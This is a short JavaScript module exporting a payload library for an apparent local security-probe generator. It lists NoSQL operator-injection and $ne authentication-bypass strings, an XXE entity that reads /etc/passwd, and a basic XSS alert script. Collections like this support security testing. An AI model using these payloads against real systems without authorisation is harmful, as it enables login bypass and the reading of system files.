// Payload library for the local probe generator.
const PAYLOADS={
  "NoSQL Injection":[
    {t:"Operator Injection",p:'{"$gt":""}'},
    {t:"Auth Bypass via $ne",p:'{"username":"admin","password":{"$ne":null}}'},
  ],
  "XXE":[
    {t:"File Read",p:'<!DOCTYPE x [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><x>&xxe;</x>'},
  ],
  "XSS":[
    {t:"Reflective Alert",p:"<script>alert(1)</script>"},
  ],
};
module.exports=PAYLOADS;
